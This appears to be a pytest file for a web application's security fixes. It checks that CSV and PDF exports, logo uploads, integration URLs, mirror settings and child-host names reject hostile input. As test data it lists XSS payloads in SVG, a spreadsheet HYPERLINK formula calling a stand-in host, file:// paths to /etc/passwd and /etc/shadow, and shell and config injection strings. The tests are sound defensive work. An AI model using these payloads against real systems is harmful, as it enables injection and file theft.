# Copyright (c) 2024-2026 Bryan Everly
# Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0).
# See the LICENSE file in the project root for the full terms.

"""ROADMAP 28.5 web application review: one test per fix.

* audit-log CSV cells never run as spreadsheet formulas (user names from
  anonymous failed logins and host names from agents reach them);
* audit-log PDF text is never ReportLab markup (``<img src=...>`` made the
  server open a local file, and any ``<font`` broke the whole export);
* the report-branding logo: exact type list (a prefix match let a quote into
  the report HTML), bytes that really are that type, SVG without script, and
  served with nosniff + a sandbox CSP;
* the Grafana / Graylog URL is http(s) and a failing body is echoed only as
  a short excerpt;
* a federation site URL is http(s) (the console links to it, the coordinator
  fetches it);
* the duplicate-script guard treats ``%`` / ``_`` as characters;
* an HTML report opened on its own runs no script;
* repository-mirror fields cannot add config lines, leave the repo directory
  or fetch ``file://`` keys;
* a child host's name and user name are plain names.
"""

import asyncio
import csv
import io
import json
import uuid
from datetime import datetime, timezone
from types import SimpleNamespace
from unittest.mock import MagicMock

import pydantic
import pytest
import sqlalchemy as sa
from fastapi import HTTPException
from PIL import Image
from sqlalchemy.orm import sessionmaker

from backend.api import audit_log as al
from backend.api import report_branding as rb
from backend.api.child_host_models import (
    CreateChildHostRequest,
    CreateWslChildHostRequest,
)
from backend.api.grafana_integration import GrafanaIntegrationRequest
from backend.api.graylog_integration import GraylogIntegrationRequest
from backend.api.reports.endpoints import REPORT_HTML_HEADERS
from backend.api.repository_mirroring_schemas import (
    MirrorCreateRequest,
    MirrorUpdateRequest,
)
from backend.persistence.db import Base
from backend.persistence.models import MessageQueue
from backend.services import federation_site_service as ssvc
from backend.services import logo_upload_check as logo
from backend.utils import output_safety as out
from backend.websocket import queue_enqueue_guards as guards

FORMULAS = ["=1+1", "+cmd", "-2+3", "@SUM(A1)", "\tx", "\rx"]


# --- output_safety helpers ---------------------------------------------------


@pytest.mark.parametrize("value", FORMULAS)
def test_a_formula_cell_gets_a_leading_quote(value):
    assert out.csv_cell(value) == "'" + value


@pytest.mark.parametrize("value", ["host-1", "10.0.0.1", "", None, 5])
def test_a_plain_cell_is_unchanged(value):
    assert out.csv_cell(value) == ("" if value is None else str(value))


def test_pdf_text_escapes_markup():
    assert out.pdf_text('<img src="/etc/hostname"/>&') == (
        '&lt;img src="/etc/hostname"/&gt;&amp;'
    )


@pytest.mark.parametrize(
    "value",
    [
        "file:///etc/passwd",
        "gopher://x",
        "javascript:alert(1)",
        "http://",
        "http://a\nb",
    ],
)
def test_check_http_url_refuses_other_schemes_and_control_characters(value):
    with pytest.raises(ValueError):
        out.check_http_url(value)


@pytest.mark.parametrize("value", ["http://10.0.0.5:3000", " https://grafana.lan/x "])
def test_check_http_url_keeps_private_and_internal_hosts(value):
    assert out.check_http_url(value) == value.strip()


def test_excerpt_bounds_an_echoed_body():
    assert out.excerpt("x" * 5000) == "x" * out.EXCERPT_CHARS + "..."
    assert out.excerpt(None) == ""


# --- audit-log export --------------------------------------------------------


def _audit_entry(**overrides):
    entry = SimpleNamespace(
        id=uuid.uuid4(),
        timestamp=datetime(2026, 1, 1, 12, 0),
        user_id=None,
        username='=HYPERLINK("http://x.invalid/?"&A1,"y")',
        action_type="LOGIN",
        entity_type="USER",
        entity_id=None,
        entity_name="+host",
        description='Failed login <img src="/etc/hostname"/> <font color=red>',
        details=None,
        ip_address="10.0.0.9",
        user_agent="@curl",
        result="FAILURE",
        error_message="-1",
        category="auth",
        entry_type="action",
    )
    for key, value in overrides.items():
        setattr(entry, key, value)
    return entry


def test_audit_csv_neutralizes_formulas():
    async def read():
        response = al._stream_audit_csv([_audit_entry()])
        return "".join([chunk async for chunk in response.body_iterator])

    rows = list(csv.reader(io.StringIO(asyncio.run(read()))))
    row = dict(zip(al._CSV_COLUMNS, rows[1]))
    assert row["username"].startswith("'=")
    assert row["entity_name"] == "'+host"
    assert row["user_agent"] == "'@curl"
    assert row["error_message"] == "'-1"
    assert row["ip_address"] == "10.0.0.9"


def test_audit_pdf_renders_hostile_text_as_text():
    # Unescaped, reportlab opened /etc/hostname as an image and the unbalanced
    # <font> raised: the export died.
    response = al._stream_audit_pdf([_audit_entry()])
    assert response.body.startswith(b"%PDF")


# --- report branding logo ----------------------------------------------------


def _png_bytes(fmt="PNG"):
    buf = io.BytesIO()
    Image.new("RGB", (4, 4), "red").save(buf, format=fmt)
    return buf.getvalue()


@pytest.mark.parametrize(
    "declared",
    ['image/png" onerror="alert(1)', "image/pngx", "text/html", "image/svg+xml2", None],
)
def test_only_the_four_exact_logo_types_are_accepted(declared):
    assert logo.normalized_type(declared) is None


def test_a_type_parameter_is_dropped():
    assert logo.normalized_type("Image/PNG; charset=binary") == "image/png"


def test_raster_bytes_must_match_the_declared_type():
    assert logo.logo_problem("image/png", _png_bytes()) is None
    assert logo.logo_problem("image/png", _png_bytes("JPEG")) == "wrong-format"
    assert logo.logo_problem("image/jpeg", b"<svg onload=alert(1)/>") == "not-an-image"


@pytest.mark.parametrize(
    "svg",
    [
        b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
        b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>',
        b'<svg xmlns="http://www.w3.org/2000/svg"><foreignObject/></svg>',
        (
            b'<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/1999/xlink">'
            + b'<a x:href="javascript:alert(1)"><text>x</text></a></svg>'
        ),
        b'<svg xmlns="http://www.w3.org/2000/svg"><image href="http://evil/x.png"/></svg>',
        b'<!DOCTYPE svg [<!ENTITY a "b">]><svg xmlns="http://www.w3.org/2000/svg"/>',
        b"<html><body>not svg</body></html>",
        b"not xml at all <",
    ],
)
def test_an_svg_with_active_content_is_refused(svg):
    assert logo.logo_problem("image/svg+xml", svg) is not None


def test_a_plain_svg_is_accepted():
    svg = (
        b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10">'
        b'<defs><linearGradient id="g"/></defs>'
        b'<rect width="10" height="10" fill="url(#g)"/><use href="#g"/></svg>'
    )
    assert logo.logo_problem("image/svg+xml", svg) is None


def _upload(content_type, data):
    return SimpleNamespace(content_type=content_type, file=io.BytesIO(data))


def test_upload_refuses_a_type_that_carries_markup():
    with pytest.raises(HTTPException) as err:
        rb.upload_logo(
            file=_upload('image/png" onerror="x', _png_bytes()),
            db=MagicMock(),
            current_user=SimpleNamespace(id=1, userid="a@b.invalid"),
        )
    assert err.value.status_code == 400


def test_upload_refuses_bytes_that_are_not_the_declared_type():
    with pytest.raises(HTTPException) as err:
        rb.upload_logo(
            file=_upload(
                "image/svg+xml", b'<svg xmlns="http://www.w3.org/2000/svg" onload="x"/>'
            ),
            db=MagicMock(),
            current_user=SimpleNamespace(id=1, userid="a@b.invalid"),
        )
    assert err.value.status_code == 400


def test_upload_refuses_an_oversized_logo_without_reading_it_all():
    data = b"\x89PNG" + b"0" * (rb._MAX_LOGO_BYTES + 10)
    with pytest.raises(HTTPException) as err:
        rb.upload_logo(
            file=_upload("image/png", data),
            db=MagicMock(),
            current_user=SimpleNamespace(id=1, userid="a@b.invalid"),
        )
    assert err.value.status_code == 413


def test_the_logo_is_served_with_nosniff_and_a_sandbox():
    row = SimpleNamespace(logo_data=b"<svg/>", logo_mime_type='image/svg+xml" x="')
    db = MagicMock()
    db.query.return_value.filter.return_value.first.return_value = row
    response = rb.get_logo(db=db)
    # A type stored before the fix is not trusted.
    assert response.media_type == "application/octet-stream"
    assert response.headers["x-content-type-options"] == "nosniff"
    assert "sandbox" in response.headers["content-security-policy"]


# --- Grafana / Graylog URL ---------------------------------------------------


@pytest.mark.parametrize(
    "model", [GrafanaIntegrationRequest, GraylogIntegrationRequest]
)
def test_integration_url_must_be_http(model):
    with pytest.raises(pydantic.ValidationError):
        model(enabled=True, use_managed_server=False, manual_url="file:///etc/passwd")
    ok = model(
        enabled=True, use_managed_server=False, manual_url="http://10.1.2.3:3000"
    )
    assert ok.manual_url == "http://10.1.2.3:3000"
    assert model(enabled=False, use_managed_server=True).manual_url is None


# --- federation site URL -----------------------------------------------------


@pytest.fixture
def fed_session():
    engine = sa.create_engine("sqlite:///:memory:")
    try:
        Base.metadata.create_all(
            engine,
            tables=[
                t
                for name, t in Base.metadata.tables.items()
                if name.startswith("federation_")
            ],
        )
        with sessionmaker(bind=engine, expire_on_commit=False)() as sess:
            yield sess
    finally:
        engine.dispose()


@pytest.mark.parametrize(
    "url", ["javascript:alert(1)//", "file:///etc", "ftp://x.example"]
)
def test_a_federation_site_url_must_be_http(fed_session, url):
    with pytest.raises(ValueError):
        ssvc.create_site(fed_session, name="s1", url=url)


def test_a_federation_site_url_cannot_be_updated_to_a_script(fed_session):
    site, _token = ssvc.create_site(fed_session, name="s1", url="https://site.lan")
    with pytest.raises(ValueError):
        ssvc.update_site(fed_session, site.id, url="javascript:alert(1)")
    assert ssvc.update_site(fed_session, site.id, url="http://10.0.0.9").url == (
        "http://10.0.0.9"
    )


# --- duplicate-script guard --------------------------------------------------


def test_a_wildcard_in_a_script_does_not_match_another_queued_script(db_session):
    host_id = str(uuid.uuid4())
    now = datetime.now(timezone.utc).replace(tzinfo=None)
    db_session.add(
        MessageQueue(
            host_id=host_id,
            message_id=str(uuid.uuid4()),
            direction="outbound",
            message_type="command",
            message_data=json.dumps(
                {"execution_id": "abc-123", "script_content": "reboot now"}
            ),
            status="pending",
            priority="normal",
            created_at=now,
        )
    )
    db_session.commit()
    assert guards._similar_recent_command(db_session, host_id, "%") is None
    assert guards._similar_recent_command(db_session, host_id, "reboot_now") is None
    assert guards._similar_recent_command(db_session, host_id, "reboot now") is not None
    assert guards._same_execution_command(db_session, host_id, "abc%") is None


# --- HTML report headers -----------------------------------------------------


def test_an_html_report_opened_alone_runs_nothing():
    csp = REPORT_HTML_HEADERS["Content-Security-Policy"]
    assert "sandbox" in csp and "default-src 'none'" in csp
    assert REPORT_HTML_HEADERS["X-Content-Type-Options"] == "nosniff"


# --- repository mirror fields ------------------------------------------------

_MIRROR = {
    "name": "debian",
    "package_manager": "apt",
    "upstream_url": "http://deb.debian.org/debian",
    "host_id": "h1",
    "suite": "bookworm",
    "components": "main contrib",
    "architectures": "amd64,arm64",
}


@pytest.mark.parametrize(
    "field, value",
    [
        ("suite", "bookworm\nset run_postmirror 1"),
        ("components", "main\nset postmirror_script /tmp/x"),
        ("architectures", "amd64;reboot"),
        ("repoid", "../../etc/x"),
        ("repo_alias", "a b"),
        ("upstream_url", "http://a.example/x\nset y"),
        ("upstream_url", "file:///etc"),
        ("gpgkey_url", "file:///etc/shadow"),
        ("signing_key_url", "rsync://keys.example/k"),
    ],
)
def test_mirror_fields_cannot_add_config_or_read_files(field, value):
    with pytest.raises(pydantic.ValidationError):
        MirrorCreateRequest(**{**_MIRROR, field: value})
    with pytest.raises(pydantic.ValidationError):
        MirrorUpdateRequest(**{field: value})


def test_plain_mirror_fields_and_rsync_upstreams_are_accepted():
    req = MirrorCreateRequest(
        **{**_MIRROR, "upstream_url": "rsync://rsync.alpinelinux.org/alpine/v3.22/main"}
    )
    assert req.components == "main contrib"
    assert MirrorUpdateRequest(repoid="epel-9", gpgkey_url="https://k.example/k").repoid


# --- child host names --------------------------------------------------------

_CHILD = {
    "distribution": "Ubuntu-24.04",
    "hostname": "web1.lan",
    "username": "ops",
    "password": "pw",
}


@pytest.mark.parametrize(
    "field, value",
    [
        ("hostname", "a\nWSL_CONF_EOF\nreboot"),
        ("hostname", "a'b"),
        ("username", "x'; reboot; echo '"),
        ("username", "-oops"),
    ],
)
def test_child_host_names_are_plain(field, value):
    with pytest.raises(pydantic.ValidationError):
        CreateWslChildHostRequest(**{**_CHILD, field: value})
    with pytest.raises(pydantic.ValidationError):
        CreateChildHostRequest(
            child_type="lxd", distribution_id="d1", **{**_CHILD, field: value}
        )


def test_plain_child_host_names_are_accepted():
    assert CreateWslChildHostRequest(**_CHILD).hostname == "web1.lan"
